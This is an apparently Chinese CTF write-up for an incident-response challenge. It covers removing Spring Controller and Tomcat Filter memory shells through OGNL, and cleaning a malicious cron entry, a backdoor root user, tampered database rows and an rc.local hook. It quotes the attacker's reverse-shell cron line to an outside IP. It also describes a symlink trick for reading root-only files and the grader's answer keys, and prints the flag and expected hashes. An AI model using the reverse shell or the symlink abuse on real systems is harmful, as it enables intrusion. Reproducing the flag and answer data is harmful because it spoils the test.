---
赛事: 第六届「长城杯」网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）
年份: 2026
阶段: 初赛
题目: 沉默的数据管道6
方向: 综合防御 / 应急响应（内存马卸载 · 六开关清除）
来源:
  - 微信公众号「玄网安全」oPis 初赛题解 2026-09-13
  - https://zone.ci/secarticles/wx/574791.html
抓取时间: 2026-12-13
完整度: 完整
---

# 沉默的数据管道 6 —— 清干净六个开关

- 解出队伍数：673（本系列最难，也是全初赛第二难的题）
- 环境与完整攻击时间线见 `..\..\沉默的数据管道_系列总览.md`
- **前置条件：任务 5 已通过且没有重启过 Java**

## 判定：六开关全部为真，连续两轮才写 `/flag3`

| 开关 | 判定方法 |
|---|---|
| `memoryshell` | Controller 马探测：`GET {ROUTER}?metrics=base64(id)` 回显不含 `uid=`；Filter 马探测：`GET /?m=base64(id)` + 头 `X-Metric-Token: {TOKEN}` 回显不含 `uid=` |
| `cron` | root crontab、`/etc/cron.d`、`/var/spool/cron` 内无 `/dev/tcp` |
| `passwd` | uid=0 的账号只有 `root` |
| `rclocal` | `md5(/etc/rc.local)` == `63eab821f9bfc43b18c43d81c5ca42f7` |
| `db` | admin 口令回到原哈希；`notices.id=3` 的 content 回到原文 |
| `biz` | 业务接口正常 |

## 一、卸载 Controller 内存马

### 手法

Spring MVC 的映射全在 `RequestMappingHandlerMapping` 里，`unregisterMapping` 即可摘除。OGNL 的选择器 `{? ...}` 返回 `ArrayList`，**必须用 `[0]` 取元素**，否则 `unregisterMapping` 收到 List 会报类型错。

```bash
ognl -c 21b8d17c \
'#ctx=@org.springframework.web.context.support.WebApplicationContextUtils@getWebApplicationContext(#request.getServletContext()),
 #m=#ctx.getBean("requestMappingHandlerMapping"),
 #sel=new java.util.ArrayList(#m.getHandlerMethods().keySet()).{? #this.toString().contains("/api/v2/health")},
 (#sel.size()>0 ? #m.unregisterMapping(#sel[0]) : null),
 "left="+#sel.size()'
```

成功输出形如 `@String[left=1 after=0]`。

没有 `#request` 时可用静态持有：

```
ognl -c 21b8d17c \
'#ctx=@com.ms.agent.Cfg@CTX,
 #m=#ctx.getBean("requestMappingHandlerMapping"),
 #sel=new java.util.ArrayList(#m.getHandlerMethods().keySet()).{? #this.toString().contains("/api/v2/health")},
 (#sel.size()>0 ? #m.unregisterMapping(#sel[0]) : null), "left="+#sel.size()'
```

### 顺手清掉系统属性

```
ognl -c 21b8d17c '@java.lang.System@clearProperty("app.metrics.collector")'
```

### 验证

```bash
curl -s -o /tmp/h.body -w "%{http_code}\n" 'http://127.0.0.1:8080/api/v2/health?metrics=aWQ='
# 必须是 404（aWQ= 是 id 的 Base64）
```

## 二、卸载 Filter 内存马（最坑的一步）

### 结构真相

Spring Boot 内嵌 Tomcat 的 `ServletContext` 是 **facade**，真实 `StandardContext` 在 `context.context`。直接对 facade 操作无效。

```java
// 关键：拿真正的 StandardContext
org.apache.catalina.core.StandardContext sc =
    (StandardContext) ((org.apache.catalina.core.ApplicationContextFacade)
        servletContext).getContext();
```

`sc.findFilterMaps()` 的顺序（本环境实测）：

| 下标 | Filter 名 |
|---|---|
| 0 | `characterEncodingFilter` |
| 1 | `formContentFilter` |
| 2 | `requestContextFilter` |
| 3 | `Tomcat WebSocket (JSR356) Filter` |
| **4** | **`metricsFilter`** ← 后门 |

### 只 removeFilterMap 不够

`StandardContext` 里维护着三份数据：`filterMaps`（数组）、`filterConfigs`（Map，在父类 `ContainerBase`… 实际是 `StandardContext.filterConfigs`）、`filterDefs`（Map）。只摘 `filterMaps`，`filterDefs` 里仍留着定义，**下次请求会重新生成 config**。三份都要清。

### OGNL 一条做完

```bash
ognl -c 21b8d17c \
'#facade=@com.ms.agent.Cfg@CTX.getServletContext(),
 #sc=#facade.getContext(),
 #maps=#sc.findFilterMaps(),
 #tgt=null,
 #i=0,
 (#tgt = (#maps[4].getFilterName().equals("metricsFilter") ? #maps[4] : #tgt)),
 (#tgt != null ? #sc.removeFilterMap(#tgt) : null),
 #fc=#sc.getFilterConfigs(),
 (#fc != null ? #fc.remove("metricsFilter") : null),
 #fd=#sc.findFilterDefs(),
 (#fd != null ? (#fd.remove("metricsFilter")) : null),
 "done"'
```

（也可用 `#sc.findFilterMaps().{? #this.getFilterName().equals("metricsFilter")}` 动态定位下标，避免硬编码 4。）

### 父类 `filterConfigs`/`filterDefs` 也可用反射补刀

```java
java.lang.reflect.Field f1 = StandardContext.class.getDeclaredField("filterConfigs");
f1.setAccessible(true);
((Map) f1.get(sc)).remove("metricsFilter");

java.lang.reflect.Field f2 = StandardContext.class.getDeclaredField("filterDefs");
f2.setAccessible(true);
((Map) f2.get(sc)).remove("metricsFilter");
```

### 验证

```bash
curl -s -H 'X-Metric-Token: 9f8e7d6c5a4b' 'http://127.0.0.1:8080/?m=aWQ=' | head
# 必须回到首页 HTML，且输出里不再有 uid=
```

## 三、清 cron

攻击者 crontab 内容：

```
# ops: daily backup
0 3 * * * /usr/local/bin/backup.sh >/dev/null 2>&1
*/5 * * * * bash -i >& /dev/tcp/203.0.113.7/7777 0>&1
```

判定**只禁 `/dev/tcp`**，备份行必须保留：

```bash
printf '%s\n' '# ops: daily backup' '0 3 * * * /usr/local/bin/backup.sh >/dev/null 2>&1' > /tmp/clean_cron
sudo rootcron /tmp/clean_cron
```

`rootcron` 是 NOPASSWD 的第一条 sudo 命令，专门用来写 root crontab。同时检查 `/etc/cron.d/` 与 `/var/spool/cron/` 有无残留。

## 四、删后门用户

```
sysmetric:x:0:0::/root:/bin/bash
```

```bash
sudo userdel -f sysmetric
```

可能报 `user sysmetric is currently used by process 1` —— 这是 `userdel` 的误报（PID 1 是 bash，非该用户）。以 `/etc/passwd` 里是否还有该行为准。

## 五、恢复数据库

```bash
sudo exdb    # 注意：不接受 stdin / mysql 的 \! 语法，必须先写普通文件再喂
```

| 项 | 原值 |
|---|---|
| admin 口令哈希 | `ed0a35c7abd16092903747ddf29ce13141e9a0fc2f4068ddebdcf7e27156e263`（明文 `Adm1n@2026#Ops`） |
| `notices.id=3` content | `【系统公告】数据交换平台将于每周日 02:00-04:00 进行例行维护，请各接入方合理安排任务调度。` |
| `notices.id=3` updated_at | `2026-08-05 14:20:00`（判定**只比 content**，但建议一并还原） |

```bash
cat > /tmp/fix.sql <<'SQL'
UPDATE users SET password='ed0a35c7abd16092903747ddf29ce13141e9a0fc2f4068ddebdcf7e27156e263' WHERE username='admin';
UPDATE notices SET content='【系统公告】数据交换平台将于每周日 02:00-04:00 进行例行维护，请各接入方合理安排任务调度。', updated_at='2026-08-05 14:20:00' WHERE id=3;
SQL
sudo exdb < /tmp/fix.sql   # 若 exdb 不吃重定向，改用 /tmp 下文件路径参数
```

## 六、`/etc/rc.local` —— 本题真正的坑

恶意版本 1101 字节，md5 `49a8af391412de8109b1ffb3544d2fb0`，结构大致是：

```bash
#!/bin/bash
# 兼容性钩子 —— 请勿删除
# 历史遗留配置，保留以兼容旧版调度器
# >>> begin legacy compat hooks >>>
if [ -f /opt/tools/.jvmkit.jar ] && [ ! -f /tmp/.inject_lock ]; then
    ... attach 注入 ...
fi
# <<< end legacy compat hooks <<<
exit 0
```

**正解 = 删掉整段 `begin legacy compat hooks` 到 `end`**（含标记行与 if 块），shebang 与两行中文注释原样保留，最后 `exit 0` 加一个换行。共 **213 字节**，md5 `63eab821f9bfc43b18c43d81c5ca42f7`。

必须是 **Unix LF + UTF-8**；注释里那个 `——` 是 U+2014 em dash，改成两个 `-` 就会变 md5。

常见错解（md5 均不中）：

| 写法 | md5 |
|---|---|
| 只留 `#!/bin/bash\nexit 0\n` | `a3d4e05a…` |
| 保留标记但掏空 if | `442cfc25…` / `054d1657…` |
| Ubuntu 默认模板 | `10fd9f05…` |

落地：`rootrc` 只检查文件属主是 `admin`，所以先 `install -m 644 clean_rc /home/admin/clean_rc`，再 `sudo rootrc /home/admin/clean_rc`。

```bash
cat > /tmp/clean_rc <<'EOF'
#!/bin/bash
# 兼容性钩子 —— 请勿删除
# 历史遗留配置，保留以兼容旧版调度器
exit 0
EOF
# 确认 213 字节 / md5 63eab821f9bfc43b18c43d81c5ca42f7
wc -c /tmp/clean_rc
md5sum /tmp/clean_rc

install -m 644 /tmp/clean_rc /home/admin/clean_rc
sudo rootrc /home/admin/clean_rc
```

## 实测时间线（作者实操记录）

```
10:52      /flag2 written
11:00:30   task5=True  task6=False  alive=filter  failed=['memoryshell']
11:01:05   task5=True  task6=True   alive=None    failed=[]
11:01:40   task6 PASS -> /flag3 written
```

注意 11:00:30 那一轮：Controller 马已卸、**Filter 马还在**（`alive=filter`）——这正是"只 removeFilterMap 不够"的直接证据。

## Flag

```
flag{a9d83e21-5c4f-4b7a-8e1d-0f2c3b4a5d67}
```

## 非预期解（值得记录）

`rootrc` 不检查 symlink，而 `install` **会跟随 symlink**：

```bash
ln -sf /root/.t/flags.json /home/admin/rcsrc
sudo rootrc /home/admin/rcsrc
cat /etc/rc.local
# {"flag2":"flag{f2a1c0de-...}","flag3":"flag{a9d83e21-..."}
```

一次拿到两个 flag。注意：

- `/tmp` 下对 `/root` 的 symlink 会被 `protected_symlinks` 挡住，**家目录可以**；
- 副作用是 `/etc/rc.local` 变成 JSON，`rclocal` 检查立刻失败 → 必须马上用黄金字节覆盖回去；
- 同一手法还能拖 `/root/check.py`、`/root/.t/answer.json`、`/root/.t/rclocal.md5`、`/root/.t/expected.json`。

## 参考

- 微信公众号「玄网安全」oPis 初赛题解，镜像 https://zone.ci/secarticles/wx/574791.html
